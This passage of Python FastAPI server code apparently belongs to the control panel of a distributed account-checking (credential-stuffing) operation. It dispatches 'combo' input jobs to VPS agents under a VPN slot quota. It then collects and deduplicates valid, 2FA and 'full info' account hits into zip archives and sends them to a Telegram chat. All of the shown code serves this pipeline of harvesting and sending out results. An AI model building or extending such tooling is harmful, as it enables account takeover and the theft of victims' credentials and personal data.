                            detail=f"Requested workers ({req_w}) exceed VPN slot quota ({max_vpn_slots})",
                        )
            lc_p = str(payload.get("local_combo_path") or "").strip().replace("\\", "/")
            if lc_p and (lc_p.startswith(("/", "~")) or ".." in lc_p.split("/") or not lc_p.startswith("input/")):
                raise HTTPException(status_code=400, detail="Invalid local_combo_path")
        await _assert_vps_access(user, body.vps_ids)
        queued = [await _push_command_to_node(vid, ctype, payload) for vid in body.vps_ids]
        return {"ok": True, "queued": queued}

    @app.get("/api/v1/jobs")
    async def list_jobs(user: dict = Depends(require_ui_auth)):
        jobs = await db.list_jobs(owner_user=_list_scope_owner(user))

        def _annotate() -> None:
            for j in jobs:
                j_owner = str(j.get("owner_user") or resolved_user)
                jdir = os.path.join(_tenant_subdir(j_owner, "jobs"), j["job_id"])
                odir = os.path.join(jdir, "outputs")
                j["outputs_count"] = len(os.listdir(odir)) if os.path.isdir(odir) else 0
                j["tg_sent"] = os.path.isfile(os.path.join(jdir, ".tg_sent"))

        await asyncio.to_thread(_annotate)
        return {"jobs": jobs, "tg_configured": bool(resolved_tg_tok and resolved_tg_chat and _is_owner(user))}

    def _split_full_cards(text: str) -> list[str]:
        return _split_full_cards_helper((text or "").replace("\r\n", "\n").replace("\r", "\n"))

    def _assemble_result_zip_sync(
        zip_name: str,
        summary_lines: list[str],
        valid_rows: list[dict],
        otp_rows: list[dict],
        zip_paths: list[str],
    ) -> tuple[str, bytes, dict]:
        merged: dict[str, list[str]] = {fn: [] for fn in ("hit_valid.txt", "hit_2fa.txt", "invalid.txt", "err.txt")}
        merged_cards: dict[str, list[str]] = {}
        seen_cards: dict[str, set[str]] = {}
        seen_valid: set[str] = set()
        seen_otp: set[str] = set()
        for row in valid_rows:
            ln = row["raw_line"].strip()
            if ln and ln not in seen_valid:
                seen_valid.add(ln)
                merged["hit_valid.txt"].append(ln)
        for row in otp_rows:
            ln = row["raw_line"].strip()
            if ln and ln not in seen_otp:
                seen_otp.add(ln)
                merged["hit_2fa.txt"].append(ln)

        for zpath in zip_paths:
            if not os.path.isfile(zpath):
                continue
            try:
                with open(zpath, "rb") as f:
                    parsed = _validate_and_read_output_zip(f.read())
                for entry_name, raw_text in parsed.items():
                    if entry_name == ".done_valid.txt":
                        continue
                    if entry_name == "full_info_upas_valid.txt" or entry_name.startswith("full_info_by_collector/"):
                        bucket_list = merged_cards.setdefault(entry_name, [])
                        bucket_seen = seen_cards.setdefault(entry_name, set())
                        for card in _split_full_cards(raw_text):
                            if card not in bucket_seen:
                                bucket_seen.add(card)
                                bucket_list.append(card)
                        continue
                    for ln in raw_text.splitlines():
                        s = ln.strip()
                        if not s:
                            continue
                        if entry_name == "hit_valid.txt":
                            if s in seen_valid:
                                continue
                            seen_valid.add(s)
                        elif entry_name == "hit_2fa.txt":
                            if s in seen_otp:
                                continue
                            seen_otp.add(s)
                        merged[entry_name].append(s)
            except Exception:
                continue

        counts = {fn: len(lines) for fn, lines in merged.items()}
        full_count = len(merged_cards.get("full_info_upas_valid.txt") or [])
        summary_txt = "\n".join(
            [
                *summary_lines,
                f"Valid    : {counts['hit_valid.txt']}",
                f"Full Info: {full_count}",
                f"2FA/OTP  : {counts['hit_2fa.txt']}",
                f"Invalid  : {counts['invalid.txt']}",
                f"Error    : {counts['err.txt']}",
            ]
        ) + "\n"
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("summary.txt", summary_txt.encode("utf-8"))
            for fn in ("hit_valid.txt", "hit_2fa.txt", "invalid.txt", "err.txt"):
                if merged[fn]:
                    zf.writestr(fn, ("\n".join(merged[fn]) + "\n").encode("utf-8"))
            for entry_name in sorted(merged_cards.keys()):
                cards = merged_cards[entry_name]
                if cards:
                    body = f"\n\n{_CARD_SEP}\n\n".join(cards) + f"\n\n{_CARD_SEP}\n"
                    zf.writestr(entry_name, body.encode("utf-8"))
        return zip_name, buf.getvalue(), counts

    async def _build_job_zip(job_id: str, owner_user: str | None = None) -> tuple[str, bytes, dict]:
        job = await db.get_job(job_id)
        if not job:
            raise HTTPException(status_code=404, detail=f"Job not found: {job_id}")
        j_owner = str(job.get("owner_user") or resolved_user)
        if owner_user is not None and j_owner != owner_user:
            raise HTTPException(status_code=403, detail="Forbidden job access")
        valid_rows = await db.export_hits(job_id, hit_type="VALID", dedup="per_job")
        otp_rows = await db.export_hits(job_id, hit_type="OTP", dedup="per_job")

        def _prep() -> tuple[str, bytes, dict]:
            out_dir = os.path.join(_tenant_subdir(j_owner, "jobs"), job_id, "outputs")
            zpaths = (
                [os.path.join(out_dir, fn) for fn in sorted(os.listdir(out_dir)) if fn.endswith(".zip")]
                if os.path.isdir(out_dir)
                else []
            )
            cfg = job.get("config") or {}
            stem = re.sub(r"[^A-Za-z0-9._-]+", "_", str(cfg.get("filename") or "").strip()).strip("._-")
            zip_name = f"{stem}_{job_id}.zip" if stem else f"{job_id}.zip"
            summary = [
                f"Job ID   : {job_id}",
                f"Input    : {stem or '-'}",
                f"VPS      : {', '.join(cfg.get('vps_ids') or []) or '-'}",
            ]
            return _assemble_result_zip_sync(zip_name, summary, valid_rows, otp_rows, zpaths)

        return await asyncio.to_thread(_prep)

    async def _build_checked_vps_zip(vps_ids: list[str], scope: str = "latest", owner_user: str | None = None) -> tuple[str, bytes, dict]:
        clean_ids = [_validate_safe_id(v, "vps_id") for v in vps_ids]
        if not clean_ids:
            raise HTTPException(status_code=400, detail="Check at least 1 VPS")
        nodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s)
        by_id = {n["vps_id"]: n for n in nodes}
        unknown = [v for v in clean_ids if v not in by_id]
        if unknown:
            raise HTTPException(status_code=404, detail=f"Unknown VPS IDs: {', '.join(unknown)}")
        if owner_user is not None:
            forb = [v for v in clean_ids if str(by_id[v].get("owner_user") or resolved_user) != owner_user]
            if forb:
                raise HTTPException(status_code=403, detail=f"Forbidden VPS IDs: {', '.join(forb)}")

        jobs = await db.list_jobs(limit=2000, owner_user=owner_user)
        job_owner_map = {j["job_id"]: str(j.get("owner_user") or resolved_user) for j in jobs}
        owner_roots = sorted({str(by_id[v].get("owner_user") or resolved_user) for v in clean_ids} | ({owner_user} if owner_user else {resolved_user}))

        def _job_zip_path(jid: str, vid: str) -> str:
            if not _VPS_ID_PAT.match(jid) or ".." in jid or not _VPS_ID_PAT.match(vid) or ".." in vid:
                return ""
            jo = job_owner_map.get(jid) or str(by_id.get(vid, {}).get("owner_user") or owner_user or resolved_user)
            jobs_root = os.path.realpath(_tenant_subdir(jo, "jobs"))
            zp = os.path.realpath(os.path.join(jobs_root, jid, "outputs", f"{vid}.zip"))
            try:
                if os.path.commonpath([jobs_root, zp]) != jobs_root:
                    return ""
            except ValueError:
                return ""
            return zp

        def _discover_pairs() -> tuple[set[tuple[str, str]], list[str]]:
            vid_set = set(clean_ids)
            pairs: set[tuple[str, str]] = set()
            if scope == "latest":
                for vid in clean_ids:
                    cur_jid = str((by_id[vid].get("telemetry") or {}).get("job_id") or "").strip()
                    if cur_jid and _VPS_ID_PAT.match(cur_jid) and ".." not in cur_jid:
                        pairs.add((cur_jid, vid))
                        continue
                    for j in jobs:
                        jid = j["job_id"]
                        zfp = _job_zip_path(jid, vid)
                        if vid in (j.get("vps_ids") or []) or (zfp and os.path.isfile(zfp)):
                            pairs.add((jid, vid))
                            break
            else:
                for j in jobs:
                    jid = j["job_id"]
                    for vid in clean_ids:
                        zfp = _job_zip_path(jid, vid)
                        if vid in (j.get("vps_ids") or []) or (zfp and os.path.isfile(zfp)):
                            pairs.add((jid, vid))
                for vid in clean_ids:
                    cur_jid = str((by_id[vid].get("telemetry") or {}).get("job_id") or "").strip()
                    if cur_jid and _VPS_ID_PAT.match(cur_jid) and ".." not in cur_jid:
                        pairs.add((cur_jid, vid))
                for ow in owner_roots:
                    jobs_dir = _tenant_subdir(ow, "jobs")
                    if os.path.isdir(jobs_dir):
                        for jid in os.listdir(jobs_dir):
                            if not _VPS_ID_PAT.match(jid) or ".." in jid:
                                continue
                            od = os.path.join(jobs_dir, jid, "outputs")
                            if not os.path.isdir(od):
                                continue
                            for vid in vid_set:
                                if os.path.isfile(os.path.join(od, f"{vid}.zip")):
                                    job_owner_map.setdefault(jid, ow)
                                    pairs.add((jid, vid))
            zpaths = sorted(
                p for p in (_job_zip_path(jid, vid) for jid, vid in pairs)
                if p and os.path.isfile(p)
            )
            return pairs, zpaths

        target_pairs, zpaths = await asyncio.to_thread(_discover_pairs)
        target_jids = sorted({jid for jid, _ in target_pairs})
        valid_rows = [
            r for r in await db.export_hits_for_vps(clean_ids, "VALID", target_jids, owner_user=owner_user)
            if (r["job_id"], r["vps_id"]) in target_pairs
        ]
        otp_rows = [
            r for r in await db.export_hits_for_vps(clean_ids, "OTP", target_jids, owner_user=owner_user)
            if (r["job_id"], r["vps_id"]) in target_pairs
        ]
        label = "_".join(clean_ids[:3]) + (f"_+{len(clean_ids) - 3}" if len(clean_ids) > 3 else "")
        zip_name = f"output_{label}_{int(time.time())}.zip"
        summary = [
            f"VPS      : {', '.join(clean_ids)}",
            f"Scope    : {scope}",
            f"Jobs     : {', '.join(target_jids) or '-'}",
        ]
        return await asyncio.to_thread(_assemble_result_zip_sync, zip_name, summary, valid_rows, otp_rows, zpaths)

    async def _send_zip_to_telegram(zip_name: str, zbytes: bytes, counts: dict) -> dict:
        if not (resolved_tg_tok and resolved_tg_chat):
            raise HTTPException(status_code=400, detail="Telegram token/chat_id not configured")
        if len(zbytes) > 49 * 1024 * 1024:
            raise HTTPException(status_code=400, detail="output.zip > 49 MB (Telegram Bot API upload limit)")
        caption = (
            f"📦 Output {zip_name}\n"
            f"VALID: {counts['hit_valid.txt']} | 2FA: {counts['hit_2fa.txt']} | "
            f"INVALID: {counts['invalid.txt']} | ERR: {counts['err.txt']}"
        )
        try:
            res = await asyncio.to_thread(
                _send_telegram_zip_sync, resolved_tg_tok, resolved_tg_chat, zip_name, zbytes, caption
            )
        except (urllib.error.URLError, OSError) as exc:
            raise HTTPException(status_code=502, detail=f"Telegram send failed: {exc}") from exc
        if res.get("ok") is not True:
            raise HTTPException(status_code=502, detail=f"Telegram API failed: {res}")
        return {"ok": True, "zip_name": zip_name, "counts": counts}

    async def _dispatch_job_tg_zip(job_id: str) -> dict:
        job = await db.get_job(job_id)
        j_owner = str((job or {}).get("owner_user") or resolved_user)
        zip_name, zbytes, counts = await _build_job_zip(job_id)
        out = await _send_zip_to_telegram(zip_name, zbytes, counts)

        def _mark_sent() -> None:
            jdir = os.path.join(_tenant_subdir(j_owner, "jobs"), job_id)
            os.makedirs(jdir, exist_ok=True)
            with open(os.path.join(jdir, ".tg_sent"), "w", encoding="utf-8") as f:
                f.write(str(time.time()))

        await asyncio.to_thread(_mark_sent)
        return out

    def _canon_folder_name(raw_name: str, job_folder_map: dict[str, str]) -> str:
        mapped = str(job_folder_map.get(raw_name) or raw_name)
        clean = re.sub(r"[^A-Za-z0-9._-]+", "_", mapped)
        clean = re.sub(r"\.\.+", "_", clean).strip("._-")
        return clean or raw_name

    @staticmethod
    def _extract_upas_from_cards(cards: list[str]) -> list[str]:
        out: list[str] = []
        for card in cards:
            pair = extract_upas_from_card(card)
            if pair:
                out.append(pair[1])
        return out

    async def _collect_merged_outputs(
        vps_ids: list[str] | None = None,
        owner_user: str | None = None,
    ) -> tuple[list[str], list[str], dict[str, dict[str, list[str]]], dict[str, dict[str, list[str]]]]:
        all_nodes, _ = await _list_nodes_live()
        all_by_id = {n["vps_id"]: n for n in all_nodes}
        if vps_ids:
            clean_ids = list(dict.fromkeys(_validate_safe_id(v, "vps_id") for v in vps_ids))
            unknown = [v for v in clean_ids if v not in all_by_id]
            if unknown:
                raise HTTPException(status_code=404, detail=f"Unknown VPS IDs: {', '.join(unknown)}")
            if owner_user is not None:
                forb = [v for v in clean_ids if str(all_by_id[v].get("owner_user") or resolved_user) != owner_user]
                if forb:
                    raise HTTPException(status_code=403, detail=f"Forbidden VPS IDs: {', '.join(forb)}")
            scoped_nodes = [all_by_id[v] for v in clean_ids]
        else:
            scoped_nodes = [
                n for n in all_nodes
                if owner_user is None or str(n.get("owner_user") or resolved_user) == owner_user
            ]
            clean_ids = [n["vps_id"] for n in scoped_nodes]
        jobs = await db.list_jobs(limit=2000, owner_user=owner_user)
        job_folder_map: dict[str, str] = {}
        for j in jobs:
            job_folder_map[j["job_id"]] = j.get("filename") or j["job_id"]
            for pvid, pfn in (j.get("per_vps_filenames") or {}).items():
                if pfn:
                    pstem = os.path.splitext(str(pfn))[0]
                    if pstem:
                        job_folder_map.setdefault(f"{j['job_id']}:{pvid}", pstem)

        valid_rows = await db.export_hits_for_vps(clean_ids, "VALID", owner_user=owner_user) if clean_ids else []
        otp_rows = await db.export_hits_for_vps(clean_ids, "OTP", owner_user=owner_user) if clean_ids else []

        arc_blobs: list[bytes] = []
        for n in scoped_nodes:
            vid = n["vps_id"]
            n_owner = str(n.get("owner_user") or resolved_user)
            az = os.path.join(_tenant_subdir(n_owner, "vps_outputs"), f"{vid}.zip")
            async with _get_job_lock(f"arc_{vid}"):
                raw_b = await asyncio.to_thread(lambda p=az: open(p, "rb").read() if os.path.isfile(p) else b"")
            if raw_b:
                arc_blobs.append(raw_b)

        jobs_roots = sorted(
            {
                _tenant_subdir(ow, "jobs")
                for ow in (
                    ({owner_user} if owner_user is not None else {resolved_user})
                    | {str(n.get("owner_user") or resolved_user) for n in scoped_nodes}
                )
            }
        )

        def _assemble_data() -> tuple[list[str], list[str], dict[str, dict[str, list[str]]], dict[str, dict[str, list[str]]]]:
            folder_lines: dict[str, dict[str, list[str]]] = {}
            folder_lines_seen: dict[str, dict[str, set[str]]] = {}
            folder_cards: dict[str, dict[str, list[str]]] = {}
            folder_cards_seen: dict[str, dict[str, set[str]]] = {}

            def _ingest(folder: str, rel: str, raw_text: str) -> None:
                if rel == ".done_valid.txt":
                    return
                fd = _canon_folder_name(folder, job_folder_map)
                if rel == "full_info_upas_valid.txt" or rel.startswith("full_info_by_collector/"):
                    cards = _split_full_cards(raw_text)
                    if not cards:
                        return
                    blist = folder_cards.setdefault(fd, {}).setdefault(rel, [])
                    bseen = folder_cards_seen.setdefault(fd, {}).setdefault(rel, set())
                    for card in cards:
                        if card not in bseen:
                            bseen.add(card)
                            blist.append(card)
                else:
                    lines = [ln.strip() for ln in raw_text.splitlines() if ln.strip()]
                    if not lines:
                        return
                    llist = folder_lines.setdefault(fd, {}).setdefault(rel, [])
                    lseen = folder_lines_seen.setdefault(fd, {}).setdefault(rel, set())
                    for s in lines:
                        if s not in lseen:
                            lseen.add(s)
                            llist.append(s)

            for raw_b in arc_blobs:
                try:
                    parsed = _validate_and_read_output_zip(raw_b, entry_checker=_is_allowed_archive_entry)
                    for entry, raw_text in parsed.items():
                        folder, rel = entry.split("/", 1)
                        _ingest(folder, rel, raw_text)
                except Exception:
                    continue

            for rel, rows in (("hit_valid.txt", valid_rows), ("hit_2fa.txt", otp_rows)):
                for r in rows:
                    ln = str(r.get("raw_line") or "").strip()
                    if ln:
                        _ingest(str(r["job_id"]), rel, ln)

            target_set = set(clean_ids)
            if target_set:
                for jobs_dir in jobs_roots:
                    if not os.path.isdir(jobs_dir):
                        continue
                    for jid in sorted(os.listdir(jobs_dir)):
                        od = os.path.join(jobs_dir, jid, "outputs")
                        if not os.path.isdir(od):
                            continue
                        for fn in sorted(os.listdir(od)):
                            if not fn.endswith(".zip"):
                                continue
                            vid = fn[:-4]
                            if vid not in target_set:
                                continue
                            try:
                                with open(os.path.join(od, fn), "rb") as f:
                                    parsed = _validate_and_read_output_zip(f.read(), entry_checker=_is_allowed_output_entry)
                                for rel, raw_text in parsed.items():
                                    _ingest(jid, rel, raw_text)
                            except Exception:
                                continue

            folders = sorted(set(folder_lines.keys()) | set(folder_cards.keys()))
            return clean_ids, folders, folder_lines, folder_cards

        return await asyncio.to_thread(_assemble_data)

    def _folder_tier_counts(fc: dict[str, list[str]]) -> dict[str, int]:
        counts: dict[str, int] = {}
        for rel, cards in fc.items():
            if rel.startswith("full_info_by_collector/") and cards:
                tkey = rel.split("/", 1)[1]
                counts[tkey] = counts.get(tkey, 0) + len(cards)
        if not counts and fc.get("full_info_upas_valid.txt"):
            for card in fc["full_info_upas_valid.txt"]:
                tkey = _infer_tier_bucket(card)
                counts[tkey] = counts.get(tkey, 0) + 1
        return counts

    async def _build_single_output_zip(vps_ids: list[str] | None = None, owner_user: str | None = None) -> tuple[str, bytes, dict]:
        clean_ids, folders, folder_lines, folder_cards = await _collect_merged_outputs(vps_ids, owner_user=owner_user)

        def _pack_zip() -> tuple[str, bytes, dict]:
            tot_v = sum(len((folder_lines.get(fd) or {}).get("hit_valid.txt") or []) for fd in folders)
            tot_f = sum(len((folder_cards.get(fd) or {}).get("full_info_upas_valid.txt") or []) for fd in folders)
            tot_o = sum(len((folder_lines.get(fd) or {}).get("hit_2fa.txt") or []) for fd in folders)
            tot_i = sum(len((folder_lines.get(fd) or {}).get("invalid.txt") or []) for fd in folders)
            tot_e = sum(len((folder_lines.get(fd) or {}).get("err.txt") or []) for fd in folders)

            valid_folders = [
                fd for fd in folders
                if ((folder_lines.get(fd) or {}).get("hit_valid.txt") or (folder_cards.get(fd) or {}))
            ]
            summary_rows = [
                f"VPS      : {', '.join(clean_ids) or '-'}",
                f"Folders  : {len(valid_folders)}",
                f"Valid    : {tot_v} (Full Info: {tot_f})",
                f"2FA/OTP  : {tot_o}",
                f"Invalid  : {tot_i}",
                f"Error    : {tot_e}",
                "",
            ]
            for fd in valid_folders:
                fl = folder_lines.get(fd) or {}
                fc = folder_cards.get(fd) or {}
                summary_rows.append(
                    f"- {fd}/ -> Valid:{len(fl.get('hit_valid.txt') or [])} "
                    f"Full:{len(fc.get('full_info_upas_valid.txt') or [])} "
                    f"2FA:{len(fl.get('hit_2fa.txt') or [])} "
                    f"Invalid:{len(fl.get('invalid.txt') or [])} Err:{len(fl.get('err.txt') or [])}"
                )

            buf = io.BytesIO()
            with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                zf.writestr("summary.txt", ("\n".join(summary_rows) + "\n").encode("utf-8"))
                for fd in valid_folders:
                    vlines = (folder_lines.get(fd) or {}).get("hit_valid.txt") or []
                    if vlines:
                        zf.writestr(f"{fd}/hit_valid.txt", ("\n".join(vlines) + "\n").encode("utf-8"))
                    for rel, cards in sorted((folder_cards.get(fd) or {}).items()):
                        if cards:
                            body = f"\n\n{_CARD_SEP}\n\n".join(cards) + f"\n\n{_CARD_SEP}\n"
                            zf.writestr(f"{fd}/{rel}", body.encode("utf-8"))

            counts = {
                "hit_valid.txt": tot_v,
                "hit_2fa.txt": tot_o,
                "invalid.txt": tot_i,
                "err.txt": tot_e,
                "full_info": tot_f,
                "folders": len(valid_folders),
            }
            return "output.zip", buf.getvalue(), counts

        return await asyncio.to_thread(_pack_zip)

    @app.post("/api/v1/results/collectors")
    async def collector_tier_counts(body: OutputZipBody, user: dict = Depends(require_ui_auth)):
        scope_owner = _list_scope_owner(user)
        if body.vps_ids:
            clean_ids = list(dict.fromkeys(_validate_safe_id(v, "vps_id") for v in body.vps_ids))
            nodes = await _assert_vps_access(user, clean_ids)
        else:
            nodes, _ = await _list_nodes_live(owner_user=scope_owner)
            clean_ids = [n["vps_id"] for n in nodes]
        target_set = set(clean_ids)

        running_pairs: list[tuple[str, str, str]] = []
        for n in nodes:
            vid = n["vps_id"]
            if vid not in target_set or n.get("effective_state") not in ("RUNNING", "ROTATING", "STARTING"):
                continue
            jid = str((n.get("telemetry") or {}).get("job_id") or "").strip()
            if jid and _VPS_ID_PAT.match(jid) and ".." not in jid:
                running_pairs.append((vid, jid, str(n.get("owner_user") or resolved_user)))

        def _count_tiers() -> dict:
            tier_counts: dict[str, int] = {k: 0 for k, _ in _COLLECTOR_TIERS}
            seen_per_job: dict[tuple[str, str], set[str]] = {}
            for vid, jid, n_owner in running_pairs:
                zp = os.path.join(_tenant_subdir(n_owner, "jobs"), jid, "outputs", f"{vid}.zip")
                try:
                    st_z = os.stat(zp)
                except OSError:
                    continue
                ckey = (zp, getattr(st_z, "st_mtime_ns", int(st_z.st_mtime * 1e9)), st_z.st_size)
                cached_fc = collector_tier_cache.get(ckey)
                if cached_fc is None:
                    try:
                        with open(zp, "rb") as f:
                            parsed = _validate_and_read_output_zip(f.read(), entry_checker=_is_allowed_output_entry)
                    except Exception:
                        continue
                    cached_fc = {}
                    for rel, raw_text in parsed.items():
                        if rel == "full_info_upas_valid.txt" or rel.startswith("full_info_by_collector/"):
                            cards = _split_full_cards(raw_text)
                            if cards:
                                cached_fc[rel] = cards
                    if len(collector_tier_cache) >= 128:
                        collector_tier_cache.pop(next(iter(collector_tier_cache)), None)
                    collector_tier_cache[ckey] = cached_fc
                fc: dict[str, list[str]] = {}
                for rel, cards in cached_fc.items():
                    seen = seen_per_job.setdefault((jid, rel), set())
                    uniq = [c for c in cards if c not in seen and not seen.add(c)]
                    if uniq:
                        fc[rel] = uniq
                for tkey, cnt in _folder_tier_counts(fc).items():
                    if tkey in tier_counts:
                        tier_counts[tkey] += cnt
            return {
                "vps_ids": clean_ids,
                "running_jobs": sorted({jid for _, jid, _ in running_pairs}),
                "tiers": [{"key": k, "label": lbl, "count": tier_counts[k]} for k, lbl in _COLLECTOR_TIERS],
                "total_cards": sum(tier_counts.values()),
            }

        return await asyncio.to_thread(_count_tiers)

    @app.post("/api/v1/results/output.zip")
    async def download_single_output_zip(body: OutputZipBody, user: dict = Depends(require_ui_auth)):
        zip_name, zbytes, _ = await _build_single_output_zip(body.vps_ids or None, owner_user=_list_scope_owner(user))
        return Response(
            zbytes,
            media_type="application/zip",
            headers={"Content-Disposition": f'attachment; filename="{zip_name}"'},
        )

    @app.post("/api/v1/results/output-zip/telegram", dependencies=[Depends(require_owner_auth)])
    async def send_single_output_zip_telegram(body: OutputZipBody):
        zip_name, zbytes, counts = await _build_single_output_zip(body.vps_ids or None)
        return await _send_zip_to_telegram(zip_name, zbytes, counts)

    @app.post("/api/v1/results/clear")
    async def clear_client_and_server_outputs(body: ClearOutputsBody, user: dict = Depends(require_ui_auth)):
        clr_mode = (body.mode or "all").strip().lower()
        if clr_mode != "all":
            raise HTTPException(status_code=400, detail="mode must be 'all'")
        scope_owner = _list_scope_owner(user)
        if body.vps_ids:
            clean_ids = list(dict.fromkeys(_validate_safe_id(v, "vps_id") for v in body.vps_ids))
            scoped_nodes = await _assert_vps_access(user, clean_ids)
            scoped = True
        else:
            scoped_nodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s, owner_user=scope_owner)
            clean_ids = [n["vps_id"] for n in scoped_nodes]
            scoped = False

        queued = [
            await _push_command_to_node(vid, "CLEAR_OUTPUTS", {"stop_first": True, "mode": "all"})
            for vid in clean_ids
        ]

        server_stats = {"vps_zips": 0, "job_dirs": 0, "hits": 0, "jobs": 0, "commands": 0, "mode": "all"}
        if body.clear_server and (clean_ids or not scoped):
            owner_roots = sorted(
                ({scope_owner} if scope_owner is not None else {resolved_user})
                | {str(n.get("owner_user") or resolved_user) for n in scoped_nodes}
            )
            node_owner_map = {n["vps_id"]: str(n.get("owner_user") or resolved_user) for n in scoped_nodes}

            async def _wipe_server_files() -> tuple[int, int]:
                vps_mod = 0
                job_mod = 0
                for ow in owner_roots:
                    vdir = _tenant_subdir(ow, "vps_outputs")
                    if os.path.isdir(vdir):
                        for fn in sorted(os.listdir(vdir)):
                            if not fn.endswith(".zip"):
                                continue
                            vid_fn = fn[:-4]
                            if scoped and (vid_fn not in clean_ids or node_owner_map.get(vid_fn) != ow):
                                continue
                            zp = os.path.join(vdir, fn)
                            async with _get_job_lock(f"arc_{vid_fn}"):
                                if await asyncio.to_thread(os.path.isfile, zp):
                                    with contextlib.suppress(OSError):
                                        await asyncio.to_thread(os.remove, zp)
                                        vps_mod += 1
                    jroot = _tenant_subdir(ow, "jobs")
                    if os.path.isdir(jroot):
                        for jid in sorted(os.listdir(jroot)):
                            jp = os.path.join(jroot, jid)
                            async with _get_job_lock(jid):
                                if not scoped:
                                    await asyncio.to_thread(shutil.rmtree, jp, True)
                                    job_mod += 1
                                    continue
                                od = os.path.join(jp, "outputs")
                                if not os.path.isdir(od):
                                    continue
                                for vid in clean_ids:
                                    if node_owner_map.get(vid) != ow:
                                        continue
                                    for ext in (".zip", ".done"):
                                        zp = os.path.join(od, f"{vid}{ext}")
                                        if await asyncio.to_thread(os.path.isfile, zp):
                                            with contextlib.suppress(OSError):
                                                await asyncio.to_thread(os.remove, zp)
                                                job_mod += 1
                return vps_mod, job_mod

            async with _get_bank_lock(_tenant_of(user)):
                vps_del, job_del = await _wipe_server_files()
                db_res = await db.clear_outputs_and_history(clean_ids if scoped else None, owner_user=scope_owner)
            server_stats = {"vps_zips": vps_del, "job_dirs": job_del, **db_res, "mode": "all"}

        await _broadcast_snapshot()
        return {"ok": True, "queued": queued, "server": server_stats, "scoped": scoped, "skipped_running": []}

    @app.post("/api/v1/results/checked/zip")
    async def download_checked_results_zip(body: CheckedResultsBody, user: dict = Depends(require_ui_auth)):
        zip_name, zbytes, _ = await _build_checked_vps_zip(body.vps_ids, scope=body.scope, owner_user=_list_scope_owner(user))
        return Response(
            zbytes,
            media_type="application/zip",
            headers={"Content-Disposition": f'attachment; filename="{zip_name}"'},
        )

    @app.post("/api/v1/results/checked/telegram", dependencies=[Depends(require_owner_auth)])
    async def send_checked_results_telegram(body: CheckedResultsBody):
        zip_name, zbytes, counts = await _build_checked_vps_zip(body.vps_ids, scope=body.scope)
        return await _send_zip_to_telegram(zip_name, zbytes, counts)

    @app.get("/api/v1/results/{job_id}/zip")
    async def download_results_zip(job_id: str, user: dict = Depends(require_ui_auth)):
        jid = _validate_safe_id(job_id, "job_id")
        async with _get_job_lock(jid):
            zip_name, zbytes, _ = await _build_job_zip(jid, owner_user=_list_scope_owner(user))
        return Response(
            zbytes,
            media_type="application/zip",
            headers={"Content-Disposition": f'attachment; filename="{zip_name}"'},
        )

    @app.post("/api/v1/results/{job_id}/telegram", dependencies=[Depends(require_owner_auth)])
    async def send_results_telegram(job_id: str):
        jid = _validate_safe_id(job_id, "job_id")
        async with _get_job_lock(jid):
            return await _dispatch_job_tg_zip(jid)

    @app.get("/api/v1/results/{job_id}")
    async def get_results(
        job_id: str,
        hit_type: str = Query(default="VALID"),
        dedup: str = Query(default="per_job"),
        format: str = Query(default="json"),
        user: dict = Depends(require_ui_auth),
    ):
        target_job = None if job_id == "all" else _validate_safe_id(job_id, "job_id")
        scope_owner = _list_scope_owner(user)
        if target_job is not None and scope_owner is not None:
            jrow = await db.get_job(target_job)
            if jrow is not None and str(jrow.get("owner_user") or resolved_user) != scope_owner:
                raise HTTPException(status_code=403, detail="Forbidden job access")
        rows = await db.export_hits(target_job, hit_type=hit_type, dedup=dedup, owner_user=scope_owner)
        if format == "txt":
            body = "\n".join(r["raw_line"] for r in rows) + ("\n" if rows else "")
            return PlainTextResponse(body, media_type="text/plain; charset=utf-8")
        return {"job_id": job_id, "hit_type": hit_type.upper(), "dedup": dedup, "count": len(rows), "hits": rows}

    @app.get("/api/v1/agent/pending-commands")
    async def pending_commands(vps_id: str = Depends(require_agent_auth)):
        cmds = await db.get_unacked_commands(vps_id)
        await db.mark_delivered([c["cmd_id"] for c in cmds])
        await _touch_seen_throttled(vps_id)
        return {"commands": cmds}

    @app.post("/api/v1/agent/register-job")
    async def register_agent_job(body: RegisterJobBody, vps_id: str = Depends(require_agent_auth)):
        jid = _validate_safe_id(body.job_id, "job_id")
        if not jid.startswith("manual_"):
            raise HTTPException(status_code=403, detail="Only manual jobs can be registered by agents")
        agent_owner = await db.get_node_owner(vps_id) or resolved_user
        existing = await db.get_job(jid)
        if existing and str(existing.get("owner_user") or resolved_user) != agent_owner:
            raise HTTPException(status_code=403, detail="Job belongs to another tenant")
        exp = (existing or {}).get("config", {}).get("vps_ids") or []
        if exp and vps_id not in exp:
            raise HTTPException(status_code=403, detail="Job already belongs to another VPS")
        stem = re.sub(r"[^A-Za-z0-9._-]+", "_", os.path.splitext(body.filename or "")[0]).strip("._-")[:40]
        await db.upsert_manual_job(jid, vps_id, stem, owner_user=agent_owner)
        await _touch_seen_throttled(vps_id)
        await hub.broadcast_ui({"type": "job_output_ready", "job_id": jid, "vps_id": vps_id, "tg_sent": False}, owner_user=agent_owner, include_owner=True)
        return {"ok": True, "job_id": jid}

    @staticmethod
    def _merge_output_maps(base: dict[str, str], incoming: dict[str, str]) -> dict[str, str]:
        out = dict(base)
        line_files = {"invalid.txt", "hit_2fa.txt", "err.txt", "hit_valid.txt", ".done_valid.txt"}
        for k, txt in incoming.items():
            if k not in out or not out[k]:
                out[k] = txt
                continue
            if not txt:
                continue
            leaf = k.rsplit("/", 1)[-1]
            if leaf in line_files:
                seen: set[str] = set()
                merged_lines: list[str] = []
                for src in (out[k], txt):
                    for raw_ln in src.splitlines():
                        ln = raw_ln.strip()
                        if not ln:
                            continue
                        dk = ln.split("|", 1)[0].strip().lower() if leaf == ".done_valid.txt" else ln
                        if dk and dk not in seen:
                            seen.add(dk)
                            merged_lines.append(ln)
                if merged_lines:
                    out[k] = "\n".join(merged_lines) + "\n"
            elif leaf == "full_info_upas_valid.txt" or "/full_info_by_collector/" in f"/{k}":
                seen_c: set[str] = set()
                merged_cards: list[str] = []
                for src in (out[k], txt):
                    for card in _split_full_cards(src):
                        if card and card not in seen_c:
                            seen_c.add(card)
                            merged_cards.append(card)
                if merged_cards:
                    out[k] = f"\n\n{_CARD_SEP}\n\n".join(merged_cards) + f"\n\n{_CARD_SEP}\n"
            else:
                out[k] = txt
        return out

